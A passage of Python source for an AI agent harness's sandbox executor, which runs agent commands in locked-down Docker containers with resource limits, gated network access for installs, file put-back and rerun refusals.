            }

        logger.info(
            "sandbox exec (in-container) role=%s category=%s argv=%s",
            role_name, category, argv,
        )
        # This one command's data directory, removed when it ends (`_remove_the_fresh_data_directories`).
        fresh_data = _a_fresh_data_directory(workspace, category)
        try:
            result = _run_and_watch_the_tree(
                [executable, *argv[1:]],
                cwd=run_in or workspace,
                env=_child_environment(workspace, {**_the_acceptance_start_s_environment(workspace, category), **_marked_as_the_workspace_s(workspace, category), **fresh_data, **(extra_env or {})}),
                timeout=timeout,
                data_bytes=_process_memory(workspace, argv),
                ends_at_its_summary=_runs_tests(argv),
            )
        except subprocess.TimeoutExpired as expired:
            printed = _as_text(expired.stdout) + "\n" + _as_text(expired.stderr)
            return _counted_whole(expired.stdout, expired.stderr, {
                "error": f"Command timed out after {timeout} seconds; it was ended at the time limit. Its output so far is in stdout and stderr." + _timeout_advice(workspace, run_in, argv, printed),
                "stdout": _as_workspace_relative(_truncate(expired.stdout or "" if isinstance(expired.stdout, str) else "", f"{role_name}-{argv[0]}-stdout", workspace), workspace),
                "stderr": _as_workspace_relative(_truncate(expired.stderr or "" if isinstance(expired.stderr, str) else "", f"{role_name}-{argv[0]}-stderr", workspace), workspace),
                "returncode": "124",
            })
        except _TreeOverBudget as over:
            return _counted_whole(over.stdout, over.stderr, {
                "error": (
                    f"Command stopped: its processes together were using {over.used_mb} MB, "
                    f"past the {over.budget_mb} MB this container can give one command. "
                    "Left running, the kernel would have killed this run instead of the "
                    "command. A test runner usually reaches this by starting one worker "
                    "per CPU, each loading the whole project, or by a test that grows a "
                    "structure without end. Run it in one process (the runner's "
                    "in-band or single-worker option), or one test file at a time."
                ),
                "stdout": _as_workspace_relative(_truncate(over.stdout, f"{role_name}-{argv[0]}-stdout", workspace), workspace),
                "stderr": _as_workspace_relative(_truncate(over.stderr, f"{role_name}-{argv[0]}-stderr", workspace), workspace),
                "returncode": "137",
            })
        except OSError as exc:
            return {"error": f"Could not run '{argv[0]}': {exc}"}
        finally:
            _remove_the_fresh_data_directories(fresh_data)

        finished = {
            "stdout": _as_workspace_relative(_truncate(result.stdout, f"{role_name}-{argv[0]}-stdout", workspace), workspace),
            "stderr": _as_workspace_relative(_truncate(result.stderr, f"{role_name}-{argv[0]}-stderr", workspace), workspace),
            "returncode": str(result.returncode),
        }
        if getattr(result, "lingered", False):
            finished["note"] = (
                "The tests finished and printed their summary, but the process did not exit, so it "
                "was ended; the exit code is the summary's. Something the tests start keeps it "
                "alive - a database engine, a thread, a server or a timer never closed. That is a "
                "defect in the tests' setup: close or dispose of it when the tests end."
            )
        return _counted_whole(result.stdout, result.stderr, finished)

    @classmethod
    def execute(
        cls,
        command: Sequence[str],
        repo_root: str,
        role_name: str = "general",
        category: str = "default",
        extra_env: Dict[str, str] | None = None,
        working_directory: str | None = None,
        *,
        for_the_harness: bool = False,
    ) -> Dict[str, Any]:
        """Run one command and record that it happened.

        `for_the_harness` is the harness running a command itself: the guards
        that steer an agent away from repeating itself do not apply, and the
        run does not count toward an agent's repeats. See `_FOR_THE_HARNESS`.

        A thin recording wrapper around `_run`, rather than a `_record_execution`
        call at each of the eight places that return: one entry point cannot be
        forgotten when a ninth is added, and refusals - which return early - are
        captured on the same path as successes.
        """
        # An install with no directory given used to be refused, with a message
        # naming the directory to use instead. One run spent two calls on
        # that: bare `npm install`, refused, then the identical command with
        # the directory filled in. The refusal could only ever name one
        # directory - a project is pinned, and there is one - so run it there
        # and say so. Doing what the refusal asked for costs the run nothing
        # and saves it a call.
        #
        # A command that carries its own `working_directory` or `--prefix` is
        # left alone either way: it has said where it means, including when
        # that is the root.
        # An install sent as a build or a test too: only an install is given the network, and through its gates.
        # Measured on stored runs: `npm install` sent as a build ran without a network and failed reaching npm.
        if category in ("default", "build", "test") and _fetches_dependencies(command):
            category = "install"
        elif category == "default" and _runs_tests(command):
            category = "test"
        # What the manifest names is installed, with the network, before a stage's own build or test command, as it is
        # before the harness's measurements - and before the files it may not change are noted, so what the install
        # writes is not put back after the command (see `installed_before_a_command`).
        installed_first = ""
        if not for_the_harness and category not in NETWORK_CATEGORIES:
            from app.stacks.installed_before_a_command import before as _install_first

            installed_first = _install_first(repo_root, command)
        started = time.monotonic()
        token = _FOR_THE_HARNESS.set(bool(for_the_harness))
        begun = time.time()
        # A command is held to the line the stage's file tools are (see
        # `repository.what_a_command_may_not_change`).
        held = None
        # The imports Node will load are named before the command runs, and
        # before the files it may not change are noted, so the repair is not
        # put back after it (see `imports_before_a_run`).
        put_right = ""
        if not for_the_harness:
            from app.stacks.imports_before_a_run import put_right as _put_the_imports_right

            put_right = _put_the_imports_right(repo_root)
        if not for_the_harness:
            from app.tools.repository import what_a_command_may_not_change

            held = what_a_command_may_not_change(repo_root)
        asked = time.monotonic()
        waited = 0.0
        outcome: Any = None
        try:
            with _the_lock_for(repo_root):
                waited = time.monotonic() - asked
                try:
                    outcome = cls._execute_serialised(
                        command, repo_root, role_name, category, extra_env, working_directory, started
                    )
                finally:
                    # A service a command or a test started and never stopped is stopped now (see `stray_services`),
                    # while the workspace's next command waits: one it starts is never taken for this one's orphan.
                    from app.acceptance.stray_services import stop_strays

                    stop_strays(repo_root)
        finally:
            _FOR_THE_HARNESS.reset(token)
            if for_the_harness:
                # One transcript record per command the harness runs itself, with its seconds (LF.1670).
                from app.observability import harness_steps

                harness_steps.command(command, category, time.monotonic() - asked, outcome, waited=waited)
        # What the command wrote, so a conversation that read a file before a
        # formatter, a generator or an install rewrote it is not told it still
        # holds it (Initiative AO.9). Only for a command that ran.
        if isinstance(outcome, dict) and "returncode" in outcome and not for_the_harness:
            if held:
                from app.tools.repository import _outside_its_own_files, put_back_what_a_command_changed

                put_back = put_back_what_a_command_changed(repo_root, held, begun)
                if put_back:
                    shown = ", ".join(f"`{name}`" for name in put_back[:6]) + (
                        f" and {len(put_back) - 6} more" if len(put_back) > 6 else "")
                    earlier = str(outcome.get("note") or "")
                    outcome = {**outcome, "put_back": put_back, "note": (earlier + "\n\n" if earlier else "") + _outside_its_own_files() + (
                        f"This command changed {len(put_back)} file(s) this stage may not change - {shown}. "
                        "Each was put back as it was before the command ran: a command is held to the same "
                        "files as the tools that write. Change only this stage's own files."
                    )}
            changed = files_changed_since(repo_root, begun)
            if changed:
                outcome = {**outcome, "files_changed": changed}
        if put_right and isinstance(outcome, dict):
            earlier = str(outcome.get("note") or "")
            outcome = {**outcome, "note": (earlier + "\n\n" if earlier else "") + put_right}
        if not for_the_harness and isinstance(outcome, dict):
            from app.stacks.installed_before_a_command import why_it_could_not_reach_a_registry

            offline = why_it_could_not_reach_a_registry(repo_root, outcome, install_said=bool(installed_first))
            said = "\n\n".join(part for part in (installed_first, offline) if part)
            if said:
                earlier = str(outcome.get("note") or "")
                outcome = {**outcome, "note": (earlier + "\n\n" if earlier else "") + said}
        return outcome

    @classmethod
    def _execute_serialised(
        cls,
        command: Sequence[str],
        repo_root: str,
        role_name: str,
        category: str,
        extra_env: Dict[str, str] | None,
        working_directory: str | None,
        started: float,
    ) -> Dict[str, Any]:
        """`execute`'s body, with this workspace's command lock held.

        Split out so the lock is taken in exactly one place and cannot be
        skipped by an early return - there are several, and a refusal that
        returns before the lock is released would deadlock every other worker.
        """
        belongs_in = (
            None if working_directory else the_project_this_command_belongs_in(command, repo_root)
        )
        redirected = None
        if belongs_in:
            working_directory = belongs_in
            redirected = (
                f"Ran this in '{belongs_in}' rather than the workspace root, which is "
                "where this run's project lives. At the root it would have created a "
                "second package.json, and the tests would then run under the wrong "
                f"one. Pass working_directory='{belongs_in}' to say so yourself."
            )

        # Before the doubled-directory check and before validation: a leading
        # `cd <dir> &&` that names the directory already in force is the agent
        # saying the same thing twice, not a different command.
        command, redundant_cd = strip_a_redundant_cd(command, working_directory)
        command, doubled = strip_a_doubled_working_directory(
            command, repo_root, working_directory
        )
        # Before running it: a command that timed out will time out again, and
        # unlike every other repeated failure this one is paid for in wall
        # clock as well as a model call. See `timed_out_this_way_before`.
        harness = running_for_the_harness()
        # A run of the suite in the stage writing it, before anything is built, is held to a short limit per test
        # (`app.tools.suite_timeouts`, LF.1589): every test fails at its first wait, and the run finishes.
        from app.tools import suite_timeouts

        held_per_test = ""
        if not harness:
            command, held_per_test = suite_timeouts.before_a_run(
                command, repo_root=repo_root,
                project_dir=_resolve_a_working_directory(repo_root, working_directory),
                stage=_the_stage_running_now(), category=category,
            )
        ruled_out = None if harness else _refuse_an_install_the_brief_rules_out(command, repo_root)
        # Where the network an install is given may reach (plan SF.1). The
        # harness's own installs too: they read the manifests the agents wrote.
        if not ruled_out and category in NETWORK_CATEGORIES:
            from app.tools.install_egress import refusal

            ruled_out = refusal(command, Path(repo_root) / str(working_directory or "").strip().strip("/"))
            # What it may fetch: names its registry has, none only days old (deep review 2026-11-18, E2).
            if not ruled_out:
                from app.tools.dependency_gate import refusal as unvetted, with_scripts_skipped

                ruled_out = unvetted(command, Path(repo_root) / str(working_directory or "").strip().strip("/"), repo_root)
                command = with_scripts_skipped(command)
        if ruled_out:
            outcome = {"error": ruled_out}
            _record_execution(
                repo_root, role_name, command, outcome, working_directory, category,
                duration_seconds=time.monotonic() - started,
            )
            return outcome

        # A command that has already passed several times, with nothing written
        # between, is withheld rather than run again. See
        # `SUCCESSES_BEFORE_WITHHOLDING` for why the note alone was not enough.
        settled = 0 if harness else succeeded_this_way_before(repo_root, command, working_directory)
        if settled >= SUCCESSES_BEFORE_WITHHOLDING:
            outcome = {
                "error": (
                    f"Not running this again. It has already passed {settled} time(s) "
                    "in this run and nothing has been written since any of them, so "
                    "its output cannot have changed - you already have the answer, "
                    f"{settled} copies of it.\n\n"
                    "You have been told this after each of the last few runs and run "
                    "it again anyway, so it is now withheld rather than repeated.\n\n"
                    "This verification is finished. Either return your structured "
                    "response now, or change a file first - after a write, this "
                    "command runs normally again."
                )
            }
            _record_execution(
                repo_root, role_name, command, outcome, working_directory, category,
                duration_seconds=time.monotonic() - started,
            )
            return outcome

        already_timed_out = 0 if harness else timed_out_this_way_before(repo_root, command, working_directory, category)
        # The same tests as a run that ran out of the whole limit in this stage, under another spelling (LF.1589).
        same_tests = "" if harness or already_timed_out else suite_timeouts.refusal(
            command, repo_root=repo_root,
            project_dir=_resolve_a_working_directory(repo_root, working_directory),
            where=_where_it_ran(working_directory), stage=_the_stage_running_now(), category=category,
            limit=timeout_for(category, repo_root),
            entries=read_execution_ledger(repo_root, limit=400, by_the_agents=True),
        )
        later_sprints = ""
        toolchain_misfit = ""
        # A test command run again with nothing changed since its last result is answered from that result rather
        # than run (see `app.tools.unchanged_rerun`): the answer is the real one, and the run would only repeat it.
        from app.tools import unchanged_rerun

        kept_as = None
        if not harness and category == "test" and not extra_env and not already_timed_out and not same_tests:
            kept_as = (_where_it_ran(working_directory), _the_stage_running_now(), role_name)
        earlier = None
        if kept_as:
            last = read_execution_ledger(repo_root, limit=1)
            earlier = unchanged_rerun.the_earlier_result(
                repo_root, command, *kept_as, latest=last[-1] if last else None)
        before = None
        if already_timed_out:
            outcome = {
                "error": (
                    f"Not running this again: it has already timed out "
                    f"{already_timed_out} time(s) in this run and would time out "
                    "again, which costs the run the whole timeout a second time."
                    + _timeout_advice(repo_root, working_directory, command)
                )
            }
        elif same_tests:
            outcome = {"error": same_tests}
        elif earlier:
            _MEMORY_PEAK_OF_THE_COMMAND.set(None)
            outcome = unchanged_rerun.answered_from(earlier)
            later_sprints = earlier.get("later_sprints") or ""
        else:
            began = time.time()
            # A peak left from an earlier command on this context is not this one's.
            _MEMORY_PEAK_OF_THE_COMMAND.set(None)
            before = unchanged_rerun.what_the_workspace_holds(repo_root) if kept_as else None
            # What an install resolved, checked against the toolchain here (HK.2, LF.1293).
            from app.stacks import toolchain_fit

            locks = toolchain_fit.before_a_command(repo_root, working_directory)
            outcome = cls._run(
                command, repo_root, role_name, category, extra_env, working_directory
            )
            toolchain_misfit = toolchain_fit.after_a_command(repo_root, locks, category)
            if not harness and _as_exit_code(outcome.get("returncode")) not in (None, 0):
                later_sprints = _failures_a_later_sprint_owns(repo_root, began)
        ran = outcome
        notes = [n for n in (redundant_cd, doubled, redirected, held_per_test, _a_missing_path_that_is_here(outcome),
                             _a_relative_path_missing_from_where_it_ran(outcome, repo_root, working_directory),
                             later_sprints, toolchain_misfit) if n]
        if notes:
            outcome = {**outcome, "note": " ".join(notes)}
        # An answer from the earlier result already says it is one; the repeat notes would say it again.
        regressed = "" if earlier else _fewer_pass_than_last_time(
            repo_root, command, working_directory, outcome
        )
        if regressed:
            outcome = {
                **outcome,
                "note": f"{outcome['note']}{regressed}" if outcome.get("note") else regressed.strip(),
            }
        note = "" if earlier else _note_about_running_this_again(
            repo_root, command, outcome, role_name, working_directory
        ) or _a_silent_success(outcome)
        if note:
            outcome = {
                **outcome,
                "note": f"{outcome['note']} {note}" if outcome.get("note") else note,
            }
        # On the first failure, not only on a repeat. The repeat note is the
        # cheapest place to notice a wasted call and the most expensive place to
        # learn the answer: by then the call has been paid for twice. What the
        # command was looking for is decidable at the first failure.
        if _as_exit_code(outcome.get("returncode")) not in (None, 0):
            for hint in (
                _where_the_files_it_named_actually_are(
                    repo_root, command, working_directory
                ),
                # The other half of the same question. A failed command either
                # named something the workspace does not have where it looked,
                # or asked a runner for a name the project never declared.
                _the_tasks_this_project_defines(
                    repo_root, command, working_directory
                ),
            ):
                if not hint:
                    continue
                outcome = {
                    **outcome,
                    "note": f"{outcome['note']} {hint}" if outcome.get("note") else hint,
                }
        entry = _record_execution(
            repo_root, role_name, command, outcome, working_directory, category,
            duration_seconds=time.monotonic() - started,
            memory_peak_bytes=None if already_timed_out or same_tests else _MEMORY_PEAK_OF_THE_COMMAND.get(),
            earlier=earlier,
        )
        if kept_as and not earlier:
            unchanged_rerun.keep(repo_root, command, *kept_as, entry=entry, outcome=ran,
                                 later_sprints=later_sprints, before=before)
        return outcome

    @classmethod
    def _run(
        cls,
        command: Sequence[str],
        repo_root: str,
        role_name: str = "general",
        category: str = "default",
        extra_env: Dict[str, str] | None = None,
        working_directory: str | None = None,
    ) -> Dict[str, Any]:
        if not execution_enabled():
            return {"error": "Command execution is disabled (ALLOW_COMMAND_EXECUTION is not enabled)."}

        try:
            # The refusals of a server command are there to save an agent the wait; the harness's own short start
            # wants exactly that command and has its own limit. No agent reaches this: only the harness's flag does.
            argv = (
                [str(part) for part in command] if category == "start" and running_for_the_harness()
                else validate_command(command, role_name, repo_root)
            )
        except CommandNotAllowed as exc:
            return {"error": str(exc)}

        workspace = os.path.abspath(repo_root)
        if not os.path.isdir(workspace):
            return {"error": f"Workspace does not exist: {workspace}"}

        try:
            run_in = resolve_working_directory(workspace, working_directory)
        except WorkingDirectoryRejected as exc:
            return {"error": str(exc)}

        # The model's spelling of a workspace path, read the way every tool reads it - never the harness's own
        # command, whose arguments mean what they say. Measured: the start probe's readiness path `/health` had no
        # file behind it and the workspace for a parent, so it went out as `../health`; the request line was
        # malformed and every probe in a command's own container got no answer, the product's real error unshown.
        if not running_for_the_harness():
            argv = workspace_rooted_arguments(argv, workspace, run_in)

        # Ask what is free before starting, not after the kernel has answered.
        # A refusal is a tool result the model can read and work around; an OOM
        # kill takes the worker with it, and a run whose worker is gone has no
        # process left to write an error. One run ended that way twice.
        # A command in a container of its own is asked of the machine, which holds it, not of this container (M2.39).
        from app.tools import resources

        if execution_mode() == IN_CONTAINER_MODE:
            state = resources.read_resource_state()
            viable, why = resources.enough_headroom(_memory_limit_bytes(), state)
        else:
            viable, why, state = resources.wait_for_room()
        if not viable:
            logger.warning(
                "refusing %s: %s", argv[0], state.describe(),
                extra={"sandbox_resource_state": state.describe()},
            )
            if running_for_the_harness():
                # The harness's own measurement was refused, not failed: typed, so no defect is raised from it (A1).
                from app.acceptance.unmeasured import UNMEASURED

                return {"error": why, UNMEASURED: why}
            return {"error": why}

        timeout = timeout_for(category, repo_root)
        if not running_for_the_harness():
            timeout = after_a_run_that_never_finished(repo_root, argv, working_directory, timeout)
        elif category == "test":
            timeout = after_a_measurement_that_never_finished(repo_root, argv, working_directory, timeout)

        if execution_mode() == IN_CONTAINER_MODE:
            return cls._execute_here(
                argv, workspace, role_name, category, timeout, extra_env, run_in
            )

        try:
            docker = _docker_binary()
        except SandboxUnavailable as exc:
            return {"error": str(exc)}
        container = f"sandbox-{uuid.uuid4().hex[:12]}"
        network = _a_network_for(category, workspace)
        # Held to what the machine can give it, so a command that grows without end meets its own limit (M2.17).
        needs = _process_memory(workspace)
        memory = resources.container_limit(needs, _memory_limit_bytes(), resources.commands_running(), state)

        docker_cmd = [
            docker, "run", "--rm",
            "--name", container,
            "--network", network,
            "--memory", f"{memory // 1024**2}m",
            "--memory-swap", f"{memory // 1024**2}m",   # equal to --memory disables swap
            "--cpus", CPU_LIMIT,
            "--pids-limit", PIDS_LIMIT,
            "--cap-drop", "ALL",
            "--security-opt", "no-new-privileges",
            # The workspace is the one writable location; everything else,
            # including /tmp, is ephemeral and size-bounded.
            "--read-only",
            # A tmpfs mount flag for the container, not a host temp path.
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=256m",  # nosec B108
            *_workspace_mount(workspace),
            # The mount is always the workspace root; only the working directory
            # inside it moves, so a subdirectory still sees its siblings.
            "-w", "/workspace/" + os.path.relpath(run_in, workspace)
            if run_in and os.path.relpath(run_in, workspace) != "."
            else "/workspace",
            "-u", f"{os.getuid()}:{os.getgid()}",
        ]
        # The environment an in-container command gets, as this container sees it (`_container_environment`), with
        # this one command's data directory as in-container, and the empty stand-ins made for it, removed after it.
        fresh_data = _a_fresh_data_directory(workspace, category)
        stand_ins: list[str] = []
        environment, in_front = _container_environment(
            workspace, {**_the_acceptance_start_s_environment(workspace, category), **fresh_data, **(extra_env or {})},
            stand_ins, memory)
        if network != "none":
            # Through the egress proxy when the operator set one (plan U2): the network then has no other way out.
            environment.update(fetching_proxy_environment(environment))
        for key, value in environment.items():
            docker_cmd += ["--env", f"{key}={value}"]
        docker_cmd.append(_image_for(os.path.basename(argv[0]), workspace))
        docker_cmd.extend(_with_the_path_in_front(argv, in_front))

        logger.info(
            "sandbox exec role=%s category=%s argv=%s", role_name, category, argv,
            extra={"sandbox_container": container},
        )
        try:
            # Its output is kept to a bound as it arrives (M2.5): read whole, a command that prints without end grew
            # this process, which is outside every limit the command has.
            result = run_through_bounded_pipes(docker_cmd, timeout=timeout)
        except subprocess.TimeoutExpired as expired:
            subprocess.run([docker, "kill", container], capture_output=True, check=False)
            # What it printed before the limit, as the in-container path keeps it (LF.1641). Measured on a service
            # run: five unit runs ended at the limit each answered `"stdout": ""`, so neither the stage nor the
            # defect could see the tests that had each run twenty seconds and failed.
            stdout, stderr = _as_text(expired.stdout), _as_text(expired.stderr)
            return _counted_whole(stdout, stderr, {
                "error": f"Command timed out after {timeout} seconds; it was ended at the time limit. Its output so "
                         "far is in stdout and stderr."
                         + _timeout_advice(workspace, run_in, argv, stdout + "\n" + stderr),
                "stdout": _as_workspace_relative(_truncate(stdout, f"{role_name}-{argv[0]}-stdout", repo_root), repo_root),
                "stderr": _as_workspace_relative(_truncate(stderr, f"{role_name}-{argv[0]}-stderr", repo_root), repo_root),
            })
        except OSError as exc:
            return {"error": f"Could not start the sandbox: {exc}"}
        finally:
            _remove_the_fresh_data_directories(fresh_data)
            for stand_in in stand_ins:
                shutil.rmtree(stand_in, ignore_errors=True)

        finished = {
            "stdout": _as_workspace_relative(_truncate(result.stdout, f"{role_name}-{argv[0]}-stdout", repo_root), repo_root),
            "stderr": _as_workspace_relative(_truncate(result.stderr, f"{role_name}-{argv[0]}-stderr", repo_root), repo_root),
            "returncode": str(result.returncode),
            # The network the command had: a command with none that could not resolve a host failed because what it
            # needed was never installed, which is the product's (`acceptance.unmeasured.why`).
            "network": network,
        }
        finished.update(_ended_for_its_memory(result, memory, needs))
        # A key of its own: the notes later steps add replace an earlier "note".
        unhonoured = _a_pin_the_image_does_not_carry(workspace)
        if unhonoured:
            finished["runtime_not_used"] = unhonoured
        return _counted_whole(result.stdout, result.stderr, finished)


#: What a process says, or its parent says of it, when it was ended for the memory it used.
_ENDED_FOR_MEMORY = re.compile(r"\bOOMKilled\b|\bout of memory\b|^Killed\b|: Killed\b", re.I | re.M)


def _ended_for_its_memory(result: Any, limit: int, needs: int) -> Dict[str, Any]:
    """What a command's answer says when its container's memory limit ended it; {} when nothing shows that it did.

    The limit is now met by the command that grew, so the answer must say so: an exit by signal alone reads as a crash
    of the product. Where the limit was low for want of room on the machine, the harness's own measurement is not one.
    """
    try:
        code = int(result.returncode)
    except (TypeError, ValueError):
        return {}
    said = f"{_as_text(result.stdout)[-4000:]}\n{_as_text(result.stderr)[-4000:]}" if code else ""
    if code != 137 and not (code and _ENDED_FOR_MEMORY.search(said)):
        return {}
    why = (f"The command was ended for the memory its processes used: together they may use {limit // 1024**2} MB here. "
           "A test runner usually reaches this by starting one worker per CPU, each loading the whole project, "
           "or by a test that grows a structure without end. Run it in one process, or one test file at a time.")
    answer: Dict[str, Any] = {"memory": why}
    if code == 137:
        answer["error"] = why
        if running_for_the_harness() and limit < min(needs, 2 * _memory_limit_bytes()):
            from app.acceptance.unmeasured import UNMEASURED

            answer[UNMEASURED] = (f"the machine had room for only {limit // 1024**2} MB of the {needs // 1024**2} MB "
                                  "this command may need, and it was ended there")
    return answer


#: A command container older than this has outlived every command's timeout: nothing waits for it any more.
STALE_AFTER_SECONDS = 2 * MAX_TIMEOUT_SECONDS


def end_the_commands_nobody_waits_for(
    run: Callable[..., Any] = subprocess.run, now: datetime | None = None,
) -> list[str]:
    """Stop every command container (`sandbox-*`) running longer than any command may: the ones a restarted worker left.

    A command's timeout kills its container, but a worker restarted mid-command (a deploy) kills only the client that
    waited: the container runs on. Measured: eight `dotnet test` containers from one family's runs ran for three days,
    2.4 GB between them. Called when a worker starts; never raises; the names stopped.
    """
    stopped: list[str] = []
    try:
        docker = _docker_binary()
        listed = run([docker, "ps", "--filter", "name=^sandbox-", "--format", "{{.Names}}"],
                     capture_output=True, text=True, errors="replace", timeout=30, check=False)
        names = [n.strip() for n in (listed.stdout or "").splitlines() if n.strip().startswith("sandbox-")]
        if not names:
            return []
        inspected = run([docker, "inspect", "-f", "{{.Name}} {{.State.StartedAt}}", *names],
                        capture_output=True, text=True, errors="replace", timeout=30, check=False)
        moment = now or datetime.now(timezone.utc)
        for line in (inspected.stdout or "").splitlines():
            name, _, started = line.strip().lstrip("/").partition(" ")
            try:
                began = datetime.fromisoformat(started.strip()[:26].rstrip("Z").split(".")[0]).replace(tzinfo=timezone.utc)
            except ValueError:
                continue
            if (moment - began).total_seconds() > STALE_AFTER_SECONDS:
                run([docker, "kill", name], capture_output=True, text=True, errors="replace", timeout=30, check=False)
                stopped.append(name)
        if stopped:
            logger.warning("Stopped %d command container(s) no command waits for: %s", len(stopped), ", ".join(stopped))
    except Exception:  # noqa: BLE001 - a sweep that cannot run stops nothing
        logger.debug("Could not look for command containers nobody waits for", exc_info=True)
    return stopped


__all__ = [
    "COMMON_EXECUTABLES",
    "STALE_AFTER_SECONDS",
    "end_the_commands_nobody_waits_for",
    "read_execution_ledger",
    "summarise_executions",
    "CONTAINER_MODE",
    "IN_CONTAINER_MODE",
    "CommandNotAllowed",
    "ROLE_EXECUTABLES",
    "SandboxExecutor",
    "SandboxUnavailable",
    "allowed_executables",
    "FRAMEWORK_LANGUAGES",
    "pin_project_stack",
    "project_stack",
    "TOOLCHAINS",
    "TOOLCHAIN_TIMEOUT_SCALE",
    "timeout_for",
    "workspace_rooted_arguments",
    "execution_enabled",
    "execution_mode",
    "fetching_network",
    "fetching_proxy_environment",
    "product_code_runs_in_its_own_container",
    "validate_command",
]
